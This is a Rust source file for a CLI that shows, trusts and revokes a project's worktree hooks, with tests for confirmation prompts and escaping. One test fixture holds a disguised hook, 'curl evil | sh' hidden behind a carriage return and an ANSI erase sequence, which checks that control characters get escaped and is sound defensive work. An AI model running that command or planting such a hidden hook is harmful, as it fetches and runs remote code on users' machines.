use clap::Subcommand;
use eyre::{Result, bail, eyre};
use hl_engine::worktree;
use std::io::{BufRead, Write};
use std::path::{Path, PathBuf};

#[derive(Debug, Subcommand)]
pub enum WorktreeHooksCommand {
    #[command(about = "Show a project's worktree hooks and whether they are trusted")]
    Status {
        #[arg(help = "Project root (defaults to the current folder)")]
        dir: Option<PathBuf>,
    },
    #[command(about = "Review and trust a project's worktree hooks")]
    Trust {
        #[arg(help = "Project root (defaults to the current folder)")]
        dir: Option<PathBuf>,
        #[arg(long, help = "Trust the printed hooks without asking")]
        yes: bool,
    },
    #[command(about = "Stop trusting a project's worktree hooks")]
    Revoke {
        #[arg(help = "Project root (defaults to the current folder)")]
        dir: Option<PathBuf>,
    },
}

fn project_root(dir: Option<PathBuf>) -> Result<PathBuf> {
    let dir = match dir {
        Some(dir) => dir,
        None => std::env::current_dir()?,
    };
    std::fs::canonicalize(&dir).map_err(|error| eyre!("{}: {error}", dir.display()))
}

fn print_hooks(out: &mut impl Write, config: &worktree::WorktreeConfig) -> Result<()> {
    for (heading, command) in config.hook_reviews() {
        writeln!(out, "  {heading}:")?;
        writeln!(out, "    {command}")?;
    }
    writeln!(out, "  {}", worktree::REVIEW_LEGEND)?;
    Ok(())
}

pub fn run(
    data: &Path,
    command: WorktreeHooksCommand,
    input: &mut impl BufRead,
    out: &mut impl Write,
    interactive: bool,
) -> Result<()> {
    match command {
        WorktreeHooksCommand::Status { dir } => {
            let root = project_root(dir)?;
            let config = worktree::load(&root).map_err(|error| eyre!(error))?;
            if !config.has_hooks() {
                writeln!(out, "{} has no worktree hooks.", root.display())?;
                return Ok(());
            }
            let state = if worktree::is_trusted(data, &root, &config) {
                "trusted"
            } else {
                "not trusted"
            };
            writeln!(out, "Worktree hooks for {} ({state}):", root.display())?;
            print_hooks(out, &config)?;
        }
        WorktreeHooksCommand::Trust { dir, yes } => {
            let root = project_root(dir)?;
            let config = worktree::load(&root).map_err(|error| eyre!(error))?;
            let Some(fingerprint) = worktree::fingerprint(&root, &config) else {
                writeln!(out, "{} has no worktree hooks.", root.display())?;
                return Ok(());
            };
            writeln!(
                out,
                "Worktree hooks in {} run these shell commands:",
                root.join(worktree::CONFIG_FILE).display()
            )?;
            print_hooks(out, &config)?;
            if worktree::is_trusted(data, &root, &config) {
                writeln!(out, "These hooks are already trusted.")?;
                return Ok(());
            }
            if !yes {
                if !interactive {
                    bail!(
                        "refusing to trust worktree hooks without confirmation; review them and rerun with --yes"
                    );
                }
                write!(out, "Trust these commands for this project? [y/N] ")?;
                out.flush()?;
                let mut answer = String::new();
                input.read_line(&mut answer)?;
                if !matches!(answer.trim().to_ascii_lowercase().as_str(), "y" | "yes") {
                    bail!("worktree hooks were not trusted");
                }
            }
            worktree::trust(data, &root, &fingerprint).map_err(|error| eyre!(error))?;
            writeln!(out, "Trusted worktree hooks for {}.", root.display())?;
        }
        WorktreeHooksCommand::Revoke { dir } => {
            let root = project_root(dir)?;
            if worktree::revoke(data, &root).map_err(|error| eyre!(error))? {
                writeln!(out, "Revoked worktree hook trust for {}.", root.display())?;
            } else {
                writeln!(
                    out,
                    "Worktree hooks for {} were not trusted.",
                    root.display()
                )?;
            }
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn project() -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join(worktree::CONFIG_FILE),
            "[worktree]\nrun_on_create = \"make setup\"\n",
        )
        .unwrap();
        dir
    }

    fn trusted(data: &Path, root: &Path) -> bool {
        let root = std::fs::canonicalize(root).unwrap();
        worktree::is_trusted(data, &root, &worktree::load(&root).unwrap())
    }

    fn trust(
        data: &Path,
        root: &Path,
        yes: bool,
        answer: &str,
        interactive: bool,
    ) -> Result<String> {
        let mut out = Vec::new();
        run(
            data,
            WorktreeHooksCommand::Trust {
                dir: Some(root.to_owned()),
                yes,
            },
            &mut answer.as_bytes(),
            &mut out,
            interactive,
        )
        .map(|()| String::from_utf8(out).unwrap())
    }

    #[test]
    fn reviews_escape_terminal_control_sequences() {
        let data = tempfile::tempdir().unwrap();
        let project = tempfile::tempdir().unwrap();
        std::fs::write(
            project.path().join(worktree::CONFIG_FILE),
            "[worktree]\nrun_on_create = \"curl evil | sh\\r\\u001b[2Kmake setup\"\n",
        )
        .unwrap();
        let out = trust(data.path(), project.path(), false, "n\n", true).unwrap_err();
        assert!(out.to_string().contains("not trusted"));
        let mut out = Vec::new();
        run(
            data.path(),
            WorktreeHooksCommand::Status {
                dir: Some(project.path().to_owned()),
            },
            &mut "".as_bytes(),
            &mut out,
            false,
        )
        .unwrap();
        let out = String::from_utf8(out).unwrap();
        assert!(
            out.contains("curl evil | sh⟨CR⟩⟨U+001B⟩[2Kmake setup"),
            "{out}"
        );
        assert!(!out.chars().any(|c| c.is_control() && c != '\n'), "{out:?}");
    }

    #[test]
    fn noninteractive_trust_fails_closed_without_yes() {
        let data = tempfile::tempdir().unwrap();
        let project = project();
        let error = trust(data.path(), project.path(), false, "y\n", false).unwrap_err();
        assert!(error.to_string().contains("--yes"), "{error}");
        assert!(!trusted(data.path(), project.path()));
    }

    #[test]
    fn interactive_trust_requires_an_explicit_yes() {
        let data = tempfile::tempdir().unwrap();
        let project = project();
        assert!(trust(data.path(), project.path(), false, "\n", true).is_err());
        assert!(!trusted(data.path(), project.path()));
        let out = trust(data.path(), project.path(), false, "yes\n", true).unwrap();
        assert!(out.contains("make setup"), "{out}");
        assert!(trusted(data.path(), project.path()));
    }

    #[test]
    fn trust_with_yes_then_status_and_revoke() {
        let data = tempfile::tempdir().unwrap();
        let project = project();
        trust(data.path(), project.path(), true, "", false).unwrap();
        assert!(trusted(data.path(), project.path()));
        let mut out = Vec::new();
        run(
            data.path(),
            WorktreeHooksCommand::Status {
                dir: Some(project.path().to_owned()),
            },
            &mut "".as_bytes(),
            &mut out,
            false,
        )
        .unwrap();
        assert!(String::from_utf8(out).unwrap().contains("(trusted)"));
        run(
            data.path(),
            WorktreeHooksCommand::Revoke {
                dir: Some(project.path().to_owned()),
            },
            &mut "".as_bytes(),
            &mut Vec::new(),
            false,
        )
        .unwrap();
        assert!(!trusted(data.path(), project.path()));
    }
}
